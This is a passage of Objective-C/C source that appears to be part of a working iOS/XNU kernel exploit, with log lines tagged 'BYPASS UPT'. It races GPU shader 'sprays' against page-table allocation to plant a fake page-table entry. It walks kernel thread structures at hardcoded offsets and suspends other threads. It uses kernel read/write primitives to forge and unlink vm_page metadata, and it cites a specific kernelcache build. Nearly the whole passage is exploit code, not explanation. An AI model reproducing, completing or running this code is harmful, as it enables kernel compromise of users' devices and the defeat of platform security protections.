            void *mp = mmap((void *)(uintptr_t)v, env->pageSize,
                            PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_FIXED, env->sharedFd, 0);
            if (mp == MAP_FAILED) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT CONC_SMAP failed tag=%d block=%llu va=0x%llx errno=%d",
                    tag, (unsigned long long)b, v, errno]);
                return -1;
            }
            *(volatile uint64_t *)(uintptr_t)v =
                0x5350524159504147ULL ^ (uint64_t)b;
        } else {
            if (mprotect((void *)(uintptr_t)v, step,
                         PROT_READ | PROT_WRITE) != 0) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT CONC_MPROTECT failed tag=%d block=%llu va=0x%llx errno=%d",
                    tag, (unsigned long long)b, v, errno]);
                return -1;
            }
            *(volatile uint64_t *)(uintptr_t)v = v;
        }
    }
    env->churnFaultedBlocks = totalBlocks;
    if (outFaultUs) *outFaultUs = (NowNs() - t0) / 1000ULL;
    return 0;
}

// One cycle of shared-page leaf-table allocations with GPU race bursts.
static int UPTLeafCycle(UPTEnv *env, int cycleIdx, int blocksPerBurst,
                        uint32_t sprayIters, int *outBuf, int *outPage) {
    (void)blocksPerBurst;
    if (outBuf) *outBuf = -1;
    if (outPage) *outPage = -1;
    if (!env || !env->churnBase || !env->churnSize) return UPT_CYCLE_ERROR;
    if (!env->sprayPSO || !env->sprayParams || !env->sprayHits)
        return UPT_CYCLE_ERROR;
    const uint64_t step = 32ULL << 20;
    uint64_t totalBlocks = env->churnSize / step;
    env->churnFaultedBlocks = 0;
    const uint32_t kDelayIters = 300000U;
    const uint64_t kFaultBudgetUs = 500ULL;
    // Sweep the gap between fault completion and GPU poll start around zero.
    static const uint32_t kMarginsUs[5] = {1500, 900, 600, 300, 50};
    uint32_t marginUs = kMarginsUs[(cycleIdx - 1) % 5];

    // 1) Calibrate: run the same shader with the same arithmetic delay on the
    // scratch self-test buffer and 1 poll iteration. Its wall time from
    // commit to completion gives GPU launch + delay duration.
    uint64_t calStart = 0;
    env->selftestActive = YES;
    id<MTLCommandBuffer> calCB =
        UPTCommitSpray(env, 1U, kDelayIters, &calStart);
    env->selftestActive = NO;
    if (!calCB) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT CAL_FAIL cycle=%d reason=commit", cycleIdx]);
        return UPT_CYCLE_ERROR;
    }
    [calCB waitUntilCompleted];
    uint64_t calNs = NowNs() - calStart;
    BOOL calOk = (calCB.status == MTLCommandBufferStatusCompleted) &&
                 (calCB.error == nil);
    if (!calOk) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT CAL_FAIL cycle=%d status=%ld err=%@",
            cycleIdx, (long)calCB.status,
            calCB.error.localizedDescription ?: @"(none)"]);
        return UPT_CYCLE_ERROR;
    }

    // 2) Commit the race shader with the same delay. It will not touch the
    // tracked buffers until after launch + kDelayIters.
    if (env->sprayHits) {
        memset(env->sprayHits.contents, 0,
               (size_t)env->nbuf * UPT_NPAGES * sizeof(uint32_t));
    }
    __sync_synchronize();
    uint64_t raceStart = 0;
    id<MTLCommandBuffer> sprayCB =
        UPTCommitSpray(env, sprayIters, kDelayIters, &raceStart);
    if (!sprayCB) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SPRAY_DISABLED cycle=%d reason=commit_failed",
            cycleIdx]);
        return UPT_CYCLE_ERROR;
    }
    uint64_t leadUs = kFaultBudgetUs + marginUs;
    uint64_t waitNs = 0;
    if (calNs > leadUs * 1000ULL) waitNs = calNs - leadUs * 1000ULL;
    uint64_t targetNs = raceStart + waitNs;
    while (NowNs() < targetNs) {
        // busy-wait to align leaf faults with GPU poll start
    }

    // 3) Fault all 128 leaf tables; faults complete about marginUs before the
    // shader starts polling the tracked pages.
    uint64_t faultT0 = NowNs();
    for (uint64_t b = 0; b < totalBlocks; ++b) {
        uint64_t v = env->churnBase + b * step;
        if (env->sharedFd >= 0) {
            void *mp = mmap((void *)(uintptr_t)v, env->pageSize,
                            PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_FIXED, env->sharedFd, 0);
            if (mp == MAP_FAILED) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT CHURN_SMAP failed cycle=%d block=%llu va=0x%llx errno=%d",
                    cycleIdx, (unsigned long long)b, v, errno]);
                return UPT_CYCLE_ERROR;
            }
            *(volatile uint64_t *)(uintptr_t)v =
                0x5350524159504147ULL ^ (uint64_t)b;
        } else {
            if (mprotect((void *)(uintptr_t)v, step,
                         PROT_READ | PROT_WRITE) != 0) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT CHURN_MPROTECT failed cycle=%d block=%llu va=0x%llx errno=%d",
                    cycleIdx, (unsigned long long)b, v, errno]);
                return UPT_CYCLE_ERROR;
            }
            *(volatile uint64_t *)(uintptr_t)v = v;
        }
    }
    env->churnFaultedBlocks = totalBlocks;
    uint64_t faultDoneNs = NowNs();
    uint64_t faultUs = (faultDoneNs - faultT0) / 1000ULL;
    int64_t endOffsetUs = (int64_t)((faultDoneNs - raceStart) / 1000ULL) -
                          (int64_t)(calNs / 1000ULL);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT RACE_TIMING cycle=%d cal_us=%llu wait_us=%llu fault_us=%llu margin_us=%u end_offset_us=%lld blocks=%llu",
        cycleIdx, (unsigned long long)(calNs / 1000ULL),
        (unsigned long long)(waitNs / 1000ULL),
        (unsigned long long)faultUs, marginUs,
        (long long)endOffsetUs, (unsigned long long)totalBlocks]);

    [sprayCB waitUntilCompleted];
    uint64_t totalMs = (NowNs() - raceStart) / 1000000ULL;
    BOOL cbErr = (sprayCB.status != MTLCommandBufferStatusCompleted) ||
                 (sprayCB.error != nil);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_BURST cycle=%d blocks=0..%llu burst=0 status=%ld err=%@ gpu_ms=%llu fault_us=%llu margin_us=%u end_offset_us=%lld",
        cycleIdx, (unsigned long long)(totalBlocks - 1),
        (long)sprayCB.status,
        sprayCB.error.localizedDescription ?: @"(none)",
        (unsigned long long)totalMs,
        (unsigned long long)faultUs, marginUs,
        (long long)endOffsetUs]);
    if (cbErr) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT SPRAY_DISABLED cycle=%d reason=command_error",
            cycleIdx]);
        return UPT_CYCLE_ERROR;
    }
    int hb = -1, hk = -1;
    if (UPTProcessHits(env, &hb, &hk)) {
        if (outBuf) *outBuf = hb;
        if (outPage) *outPage = hk;
        return UPT_CYCLE_HIT;
    }
    return UPT_CYCLE_OK;
}

static int UPTCountLeafLandings(UPTEnv *env, const char *tag) {
    int leafCount = 0;
    int chunkCount = 0;
    int chunkFreed = 0;
    int canaryCount = 0;
    int otherCount = 0;
    for (int b = 0; b < env->nbuf; ++b) {
        UPTBuf *bb = &env->bufs[b];
        for (int k = 0; k < UPT_NPAGES; ++k) {
            if (!bb->havePT[k] || !bb->managed[k]) continue;
            uint64_t aw = 0;
            if (!KReadU64(bb->alias[k], &aw)) continue;
            if (UPTLooksLikeLeafPte(aw)) {
                ++leafCount;
                if (leafCount <= 16) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT LEAF_LIKE tag=%s buf=%d page=%d pa=0x%llx entry0=0x%llx",
                        tag, b, k, bb->pa[k], aw]);
                }
            } else if (((aw >> 60) & 0xfULL) == 0xDULL) {
                ++chunkCount;
                uint64_t ci = (aw >> 32) & 0xffffULL;
                uint64_t pi = aw & 0xffffffffULL;
                if (ci < (uint64_t)env->chunkCount &&
                    pi < (uint64_t)env->chunkPages && env->chunks) {
                    uint8_t *cva = env->chunks[ci] + (size_t)pi * env->pageSize;
                    int rc = madvise(cva, env->pageSize, MADV_DONTNEED);
                    int er = errno;
                    if (rc == 0) ++chunkFreed;
                    if (chunkCount <= 16) {
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT CHUNK_LIKE tag=%s buf=%d page=%d pa=0x%llx chunk=%llu pageIdx=%llu va=%p rc=%d errno=%d",
                            tag, b, k, bb->pa[k], ci, pi, cva, rc, er]);
                    }
                }
            } else if (aw == bb->canary[k]) {
                ++canaryCount;
            } else {
                ++otherCount;
                if (otherCount <= 16) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT OTHER tag=%s buf=%d page=%d pa=0x%llx raw0=0x%llx",
                        tag, b, k, bb->pa[k], aw]);
                }
            }
        }
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT LEAF_SCAN tag=%s leaf=%d chunkData=%d chunkFreed=%d canary=%d other=%d",
        tag, leafCount, chunkCount, chunkFreed, canaryCount, otherCount]);
    return leafCount;
}

static BOOL UPTSprayFakePteSelfTest(UPTEnv *env) {
    if (!env || !env->selftestBase || !env->selftestBuf ||
        !env->sprayHits || !env->sprayDataWords || !env->markerValid)
        return NO;
    const uint64_t kPAMask = 0x0000ffffffffc000ULL;
    uint64_t *page = (uint64_t *)env->selftestBase;
    size_t nq = env->pageSize / 8;
    for (size_t i = 0; i < nq; ++i) page[i] = 0;
    uint64_t fakePte = (env->markerPA & kPAMask) | 0x0060000000000c43ULL;
    page[0] = fakePte;
    memset(env->sprayHits.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t));
    memset(env->sprayDataWords.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t));
    __sync_synchronize();
    uint64_t t0 = 0;
    env->selftestActive = YES;
    id<MTLCommandBuffer> cb = UPTCommitSpray(env, 10000U, 0U, &t0);
    env->selftestActive = NO;
    if (!cb) return NO;
    [cb waitUntilCompleted];
    BOOL cbOk = (cb.status == MTLCommandBufferStatusCompleted) &&
        (cb.error == nil);
    int hb = -1, hk = -1;
    BOOL hit = UPTProcessHits(env, &hb, &hk);
    uint64_t expect = (env->markerPA & kPAMask) |
        (fakePte & 0x31cULL) | 0x0060000000000c43ULL;
    uint64_t got = page[2047];
    // During the selftest every buffer binding points at selftestBuf, so any
    // winning binding index aliases page 0; only the page index must be 0.
    BOOL match = hit && hb >= 0 && hk == 0 && got == expect;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_PTE_SELFTEST cb=%d hit=%d buf=%d page=%d entry2047=0x%llx expect=0x%llx match=%d gpu_ms=%llu",
        cbOk ? 1 : 0, hit ? 1 : 0, hb, hk, got, expect,
        match ? 1 : 0, (unsigned long long)((NowNs() - t0) / 1000000ULL)]);
    for (size_t i = 0; i < nq; ++i) page[i] = 0;
    memset(env->sprayHits.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t));
    if (env->sprayDataWords) {
        memset(env->sprayDataWords.contents, 0,
               (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t));
    }
    return match;
}

static BOOL UPTSprayDataHitSelfTest(UPTEnv *env) {
    if (!env || !env->selftestBase || !env->selftestBuf ||
        !env->sprayHits || !env->sprayDataWords) return NO;
    uint64_t *page = (uint64_t *)env->selftestBase;
    size_t nq = env->pageSize / 8;
    for (size_t i = 0; i < nq; ++i) page[i] = 0;
    const uint64_t dw = 0xD000000000000042ULL;
    page[0] = dw;
    memset(env->sprayHits.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t));
    memset(env->sprayDataWords.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t));
    __sync_synchronize();
    uint64_t t0 = 0;
    env->selftestActive = YES;
    id<MTLCommandBuffer> cb = UPTCommitSpray(env, 10000U, 0U, &t0);
    env->selftestActive = NO;
    if (!cb) return NO;
    [cb waitUntilCompleted];
    uint32_t hit0 = ((uint32_t *)env->sprayHits.contents)[0];
    uint64_t got = ((uint64_t *)env->sprayDataWords.contents)[0];
    BOOL match = hit0 == 2u && got == dw;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT SPRAY_DATAHIT_SELFTEST status=%ld hit=%u data=0x%llx expect=0x%llx match=%d",
        (long)cb.status, hit0, got, dw, match ? 1 : 0]);
    for (size_t i = 0; i < nq; ++i) page[i] = 0;
    memset(env->sprayHits.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint32_t));
    memset(env->sprayDataWords.contents, 0,
           (size_t)UPT_NBUF * UPT_NPAGES * sizeof(uint64_t));
    return match;
}

static void UPTProbeStaleGPU(UPTEnv *env) {
    if (!env || !env->queue || !env->readback || !env->writer) return;
    int pb = -1, pk = -1;
    uint64_t paw = 0, ppa = 0;
    for (int b = 0; b < env->nbuf && pb < 0; ++b) {
        UPTBuf *bb = &env->bufs[b];
        for (int k = 0; k < UPT_NPAGES; ++k) {
            if (!bb->havePT[k] || !bb->managed[k]) continue;
            uint64_t aw = 0;
            if (!KReadU64(bb->alias[k], &aw)) continue;
            if (((aw >> 60) & 0xfULL) == 0xDULL) {
                pb = b; pk = k; paw = aw; ppa = bb->pa[k];
                break;
            }
        }
    }
    if (pb < 0) {
        BypassLog(@"BYPASS UPT STALE_GPU_PROBE no_recycled_page_found");
        return;
    }
    UPTBuf *bb = &env->bufs[pb];
    NSString *rerr = GPUCopyPooled(env->queue, bb->buf,
                                   (NSUInteger)pk * env->pageSize,
                                   env->readback, 0, env->pageSize, NULL);
    uint64_t gread0 = rerr ? 0 :
        ((const uint64_t *)env->readback.contents)[0];
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT STALE_GPU_PROBE found buf=%d page=%d pa=0x%llx alias0=0x%llx gpuRead0=0x%llx readErr=%@",
        pb, pk, ppa, paw, gread0, rerr ?: @"none"]);
    const uint64_t magic = 0x1122334455667788ULL;
    BOOL wrote = UPTGPUWrite64(env, pb, pk, 0x800ULL, magic);
    uint64_t after = 0;
    KReadU64(ppa + 0x800ULL, &after);
    NSString *rerr2 = GPUCopyPooled(env->queue, bb->buf,
                                    (NSUInteger)pk * env->pageSize,
                                    env->readback, 0, env->pageSize, NULL);
    uint64_t gafter = rerr2 ? 0 :
        ((const uint64_t *)env->readback.contents)[0x100];
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT STALE_GPU_PROBE_RESULT wrote=%d aliasAfter=0x%llx gpuAfter=0x%llx magic=0x%llx landed=%d readErr=%@",
        wrote ? 1 : 0, after, gafter, magic,
        after == magic ? 1 : 0, rerr2 ?: @"none"]);
}

static BOOL UPTIsKernelVA(uint64_t p) {
    return p >= 0xffffff8000000000ULL && ((p >> 48) == 0xffffULL);
}

// Locate the Terminus thread that is currently executing and return its
// kernel thread pointer plus the packed per-CPU base/cpu-number field that
// XNU uses to resolve PERCPU_GET(free_pages).
static BOOL UPTFindCurrentThread(uint64_t *outThread, uint64_t *outPacked,
                                 uint64_t *outCpuDatap) {
    if (outThread) *outThread = 0;
    if (outPacked) *outPacked = 0;
    if (outCpuDatap) *outCpuDatap = 0;
    if (!gProcInfo.valid || !gProcInfo.proc) return NO;
    uint64_t tid = 0;
    int trc = pthread_threadid_np(NULL, &tid);
    int lastScanned = 0;
    // The per-process uthread list is mutated while threads start/exit. A
    // single walk can hit a stale link before reaching our node, so retry
    // without per-node logging and match only by exact thread_id.
    for (int attempt = 0; attempt < 12; ++attempt) {
        uint64_t firstRaw = 0;
        if (!KReadU64(gProcInfo.proc + 0x90ULL, &firstRaw)) {
            usleep(500);
            continue;
        }
        uint64_t firstU = CanonPtr(firstRaw);
        if (!UPTIsKernelVA(firstU)) {
            usleep(500);
            continue;
        }
        uint64_t curU = firstU;
        int n = 0;
        BOOL ended = NO;
        while (curU && n < 256) {
            uint64_t thread = curU - 0x5d0ULL;
            if (!UPTIsKernelVA(thread)) break;
            uint64_t nextRaw = 0, tidWord = 0;
            BOOL rn = KReadU64(curU + 0x118ULL, &nextRaw);
            BOOL tidRead = NO;
            // thread_id lives at thread+0x4e8. Only read it when the 8-byte
            // access stays inside the same mapped 4KB page.
            if (((thread & 0xfffULL) + 0x4f0ULL) <= 0x1000ULL) {
                tidRead = KReadU64(thread + 0x4e8ULL, &tidWord);
            }
            if (tidRead && tidWord == tid) {
                uint64_t packed = 0, cpud = 0;
                if (KReadU64(thread + 0x1b0ULL, &packed) &&
                    KReadU64(thread + 0x1b8ULL, &cpud) && cpud != 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT FREEINJ_THREAD chosen=0x%llx packed=0x%llx cpud=0x%llx cpu=%u tid=0x%llx attempt=%d node=%d trc=%d",
                        thread, packed, cpud,
                        (uint32_t)(packed & 0xffffULL), tid, attempt, n,
                        trc]);
                    if (outThread) *outThread = thread;
                    if (outPacked) *outPacked = packed;
                    if (outCpuDatap) *outCpuDatap = cpud;
                    return YES;
                }
            }
            if (!rn) break;
            uint64_t nextU = CanonPtr(nextRaw);
            if (nextU == firstU) {
                ended = YES;
                break;
            }
            if (!UPTIsKernelVA(nextU)) break;
            curU = nextU;
            ++n;
        }
        lastScanned = n + 1;
        if (ended) usleep(2000);
        else usleep(500);
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT FREEINJ_THREAD_UNRESOLVED tid=0x%llx lastScanned=%d trc=%d",
        tid, lastScanned, trc]);
    return NO;
}

typedef struct {
    BOOL ptrOk;
    BOOL readOk;
    BOOL clean;
    BOOL tailOk;
    uint16_t wire;
    uint8_t qs;
    uint32_t objp;
    uint64_t next;
    uint64_t q[8];
} UPTFreePageInfo;

static BOOL UPTMetaPtrOk(uint64_t p) {
    return UPTIsKernelVA(p) && p >= gVM.pagesPtr && p < gVM.pagesEnd &&
        ((p - gVM.pagesPtr) & 0x3fULL) == 0;
}

static void UPTReadFreePageInfo(uint64_t va, UPTFreePageInfo *out) {
    memset(out, 0, sizeof(*out));
    out->ptrOk = UPTMetaPtrOk(va);
    if (!out->ptrOk) return;
    out->readOk = KReadBytes(va, out->q, sizeof(out->q));
    if (!out->readOk) return;
    memcpy(&out->wire, ((const uint8_t *)out->q) + 0x28, 2);
    out->qs = (uint8_t)((out->q[5] >> 16) & 0x0fULL);
    out->objp = (uint32_t)(out->q[3] >> 32);
    out->next = out->q[0];
    out->tailOk = (out->next == 0) || UPTMetaPtrOk(out->next);
    out->clean = (out->wire == 0 && out->objp == 0 &&
                  (out->qs == 0 || out->qs == 3 || out->qs == 4));
}

static void UPTRestorePageMeta(uint64_t metaVA, const uint64_t before[8],
                               const uint64_t current[8]) {
    for (int i = 7; i >= 0; --i) {
        if (before[i] == current[i]) continue;
        krw_kwrite64_exact(metaVA + (uint64_t)i * 8ULL, before[i]);
    }
}

static int UPTSuspendOtherThreads(thread_act_array_t *outList,
                                    mach_msg_type_number_t *outCount) {
    if (outList) *outList = NULL;
    if (outCount) *outCount = 0;
    uint64_t selfTid = 0;
    pthread_threadid_np(NULL, &selfTid);
    thread_act_array_t list = NULL;
    mach_msg_type_number_t count = 0;
    kern_return_t kr = task_threads(mach_task_self(), &list, &count);
    if (kr != KERN_SUCCESS || !list) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_SUSPEND task_threads kr=%d count=%u",
            kr, (unsigned)count]);
        return -1;
    }
    int suspended = 0;
    for (mach_msg_type_number_t i = 0; i < count; ++i) {
        struct thread_identifier_info ti;
        mach_msg_type_number_t tiCount =
            sizeof(ti) / sizeof(natural_t);
        memset(&ti, 0, sizeof(ti));
        kern_return_t ir = thread_info(list[i], THREAD_IDENTIFIER_INFO,
                                       (int *)&ti, &tiCount);
        if (ir == KERN_SUCCESS && ti.thread_id == selfTid) continue;
        struct thread_extended_info ei;
        mach_msg_type_number_t eiCount = sizeof(ei) / sizeof(natural_t);
        memset(&ei, 0, sizeof(ei));
        kern_return_t er = thread_info(list[i], THREAD_EXTENDED_INFO,
                                       (int *)&ei, &eiCount);
        if (er == KERN_SUCCESS && strstr(ei.pth_name, "ANEServices")) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_SUSPEND_SKIP tid=0x%llx name=%s",
                ti.thread_id, ei.pth_name]);
            continue;
        }
        if (thread_suspend(list[i]) == KERN_SUCCESS) ++suspended;
    }
    if (outList) *outList = list;
    if (outCount) *outCount = count;
    return suspended;
}

static void UPTResumeOtherThreads(thread_act_array_t *list,
                                  mach_msg_type_number_t *count) {
    if (!list || !*list) return;
    uint64_t selfTid = 0;
    pthread_threadid_np(NULL, &selfTid);
    for (mach_msg_type_number_t i = 0; count && i < *count; ++i) {
        struct thread_identifier_info ti;
        mach_msg_type_number_t tiCount =
            sizeof(ti) / sizeof(natural_t);
        memset(&ti, 0, sizeof(ti));
        kern_return_t ir = thread_info((*list)[i], THREAD_IDENTIFIER_INFO,
                                       (int *)&ti, &tiCount);
        if (ir == KERN_SUCCESS && ti.thread_id == selfTid) continue;
        thread_resume((*list)[i]);
    }
    for (mach_msg_type_number_t i = 0; count && i < *count; ++i) {
        mach_port_deallocate(mach_task_self(), (*list)[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)*list,
                  (vm_size_t)((*count) * sizeof(thread_t)));
    *list = NULL;
    if (count) *count = 0;
}

// Map one 32MB churn block's first page from the already-resident shared
// file page. If fault is true, write it to force only a leaf-page-table
// allocation (the 64GB-window intermediate L1 table must already exist).
static BOOL UPTMapSharedChurnBlock(UPTEnv *env, uint64_t block, BOOL fault,
                                   uint64_t *outVA) {
    if (outVA) *outVA = 0;
    if (!env || env->sharedFd < 0 || !env->churnBase || !env->churnSize)
        return NO;
    const uint64_t step = 32ULL << 20;
    if (block + 1 > env->churnSize / step) return NO;
    uint64_t va = env->churnBase + block * step;
    void *mp = mmap((void *)(uintptr_t)va, env->pageSize,
                    PROT_READ | PROT_WRITE, MAP_SHARED | MAP_FIXED,
                    env->sharedFd, 0);
    if (mp == MAP_FAILED) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_MAP_FAIL block=%llu va=0x%llx errno=%d",
            (unsigned long long)block, va, errno]);
        return NO;
    }
    if (fault) {
        *(volatile uint64_t *)(uintptr_t)va =
            0x5350524159504147ULL ^ block;
    }
    if (outVA) *outVA = va;
    return YES;
}

static BOOL UPTRestoreSyntheticMeta(uint64_t metaVA,
                                    const uint64_t before[8],
                                    const uint64_t desired[8]) {
    BOOL ok = YES;
    for (int i = 0; i < 8; ++i) {
        if (before[i] == desired[i]) continue;
        if (krw_kwrite64_synth_quiet(metaVA + (uint64_t)i * 8ULL,
                                     before[i]) != KRWStatusOK) {
            ok = NO;
        }
    }
    return ok;
}

// Exact nonzero 64-bit write to an aligned qword.  The subtype-9 max carrier
// is atomic when the requested value is numerically greater than the current
// one (so live list links are never transiently cleared).  The zero+max
// composition is used only when the value decreases and is always read back.
static BOOL UPTLiveWriteQword(uint64_t addr, uint64_t value) {
    if ((addr & 7ULL) != 0 || value == 0) return NO;
    uint64_t orig = 0;
    if (!KReadU64(addr, &orig)) return NO;
    if (orig == value) return YES;
    int st = (value > orig) ? krw_kmax64_quiet(addr, value) :
        krw_kwrite64_synth_quiet(addr, value);
    if (st != KRWStatusOK) return NO;
    uint64_t got = 0;
    return KReadU64(addr, &got) && got == value;
}

static BOOL UPTLiveWrite32(uint64_t addr, uint32_t value) {
    uint64_t base = addr & ~7ULL;
    uint64_t orig = 0;
    if (!KReadU64(base, &orig)) return NO;
    uint64_t desired = (addr & 4ULL) ?
        ((orig & 0x00000000ffffffffULL) | ((uint64_t)value << 32)) :
        ((orig & 0xffffffff00000000ULL) | (uint64_t)value);
    if (desired == orig) return YES;
    if (desired == 0) return NO;
    return UPTLiveWriteQword(base, desired);
}

static BOOL UPTLivePlan32(uint64_t addr, uint32_t value) {
    uint64_t base = addr & ~7ULL;
    uint64_t orig = 0;
    if (!KReadU64(base, &orig)) return NO;
    uint64_t desired = (addr & 4ULL) ?
        ((orig & 0x00000000ffffffffULL) | ((uint64_t)value << 32)) :
        ((orig & 0xffffffff00000000ULL) | (uint64_t)value);
    return desired == orig || desired != 0;
}

// Fully detach an idle page from its old page queue, VM object memq/hash
// bucket, and resident count before it is forged into a free page.  The
// previous v198 run left these backlinks in place: pageout then reached the
// recycled page from the stale inactive queue while vmp_object was zero and
// dereferenced the packed-object base as a vm_object.  Validate every link
// first, then unlink.  All layouts below were confirmed against the shipped
// 24A446 kernelcache (vm_object memq at +0, memq_hint at +0x20,
// resident_page_count at +0x2c; hash globals at __DATA_CONST 0x7de145c).
static BOOL UPTUnlinkIdleTarget(uint64_t metaVA, uint64_t live[8]) {
    if (!UPTMetaPtrOk(metaVA) || !live) return NO;
    uint16_t wire = (uint16_t)(live[5] & 0xffffULL);
    uint8_t qs = (uint8_t)((live[5] >> 16) & 0x0fULL);
    uint8_t sp = (uint8_t)((live[5] >> 20) & 0x03ULL);
    BOOL canonical = (live[5] & 0x00800000ULL) != 0;
    if (wire != 0 || !canonical || live[1] != 0 || sp != 0 ||
        !(qs == 10 || qs == 11 || qs == 12)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=state meta=0x%llx qs=%u sp=%u wire=%u canon=%d q1=0x%llx",
            metaVA, qs, sp, wire, canonical ? 1 : 0, live[1]]);
        return NO;
    }
    uint32_t objPacked = (uint32_t)(live[3] >> 32);
    if (objPacked == 0 || live[4] == ~0ULL || live[2] == 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=no_object meta=0x%llx objp=0x%x off=0x%llx q2=0x%llx",
            metaVA, objPacked, live[4], live[2]]);
        return NO;
    }
    uint64_t objVA = UPTQueueUnpack(objPacked);
    if (!UPTIsKernelVA(objVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=object_va meta=0x%llx obj=0x%llx",
            metaVA, objVA]);
        return NO;
    }
    uint32_t pP = UPTQueuePack(metaVA);
    if ((uint64_t)UPTQueueUnpack(pP) != metaVA) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=pack");
        return NO;
    }

    // Make the target look busy while we spend KRW reads validating links.
    // In the actual 24A446 vm_page flags word, vmp_busy is bit 2 of byte
    // 0x2c (q5 bit 34), not bit 0 of that byte.
    const uint64_t kActualBusyBit = 1ULL << 34;
    uint64_t oldQ5 = live[5];
    uint64_t busyQ5 = oldQ5 | kActualBusyBit;
    BOOL busyChanged = (busyQ5 != oldQ5);
    if (busyChanged) {
        if (!UPTLiveWriteQword(metaVA + 0x28ULL, busyQ5)) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=busy_write meta=0x%llx q5=0x%llx busy=0x%llx",
                metaVA, oldQ5, busyQ5]);
            return NO;
        }
        KReadU64(metaVA + 0x28ULL, &live[5]);
        if (live[5] != busyQ5) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=busy_verify meta=0x%llx got=0x%llx want=0x%llx",
                metaVA, live[5], busyQ5]);
            return NO;
        }
    }

    // ---- Page queue (q_state 11 = anonymous, 12 = inactive) ----
    uint64_t headStatic = (qs == 11) ? 0xfffffff00b774640ULL :
        ((qs == 12) ? 0xfffffff00b774680ULL : 0ULL);
    uint64_t headVA = headStatic ? (headStatic + gSlide) : 0ULL;
    if (headVA) {
        uint32_t headP = UPTQueuePack(headVA);
        if ((uint64_t)UPTQueueUnpack(headP) != headVA) {
            goto fail_busy;
        }
    }
    uint32_t nextP = (uint32_t)(live[0] & 0xffffffffULL);
    uint32_t prevP = (uint32_t)(live[0] >> 32);
    uint64_t nextVA = UPTQueueUnpack(nextP);
    uint64_t prevVA = UPTQueueUnpack(prevP);
    if (qs == 10) {
        // Active global queue: we intentionally do not hardcode its head.
        // Unlink generically; if a neighbor is the queue sentinel (outside
        // vm_pages), the backlink read/write below works on its next/prev
        // packed pair exactly like on a vm_page.
        if (!UPTIsKernelVA(nextVA) || !UPTIsKernelVA(prevVA) ||
            nextVA == metaVA || prevVA == metaVA) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_links meta=0x%llx qs=%u next=0x%x prev=0x%x",
                metaVA, qs, nextP, prevP]);
            goto fail_busy;
        }
    } else if (!UPTPageQueuePtrValid(nextP, headVA) ||
        !UPTPageQueuePtrValid(prevP, headVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_links meta=0x%llx qs=%u next=0x%x prev=0x%x head=0x%llx",
            metaVA, qs, nextP, prevP, headVA]);
        goto fail_busy;
    }
    if (nextVA == metaVA || prevVA == metaVA) {
        BypassLog(@"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_self");
        goto fail_busy;
    }
    uint64_t headQ = 0;
    if (headVA && !KReadU64(headVA, &headQ)) goto fail_busy;
    if (headVA && nextVA == headVA) {
        if ((uint32_t)(headQ >> 32) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_next_head head=0x%llx headQ=0x%llx p=0x%x",
                headVA, headQ, pP]);
            goto fail_busy;
        }
    } else {
        uint64_t nq = 0;
        if (!KReadU64(nextVA, &nq) || (uint32_t)(nq >> 32) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_next_back next=0x%llx nq=0x%llx p=0x%x",
                nextVA, nq, pP]);
            goto fail_busy;
        }
    }
    if (headVA && prevVA == headVA) {
        if ((uint32_t)(headQ & 0xffffffffULL) != pP) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT FREEINJ_UNLINK_REJECT reason=queue_prev_head head=0x%llx headQ=0x%llx p=0x%x",
                headVA, headQ, pP]);
            goto fail_busy;
        }
    } else {
        uint64_t pq = 0;
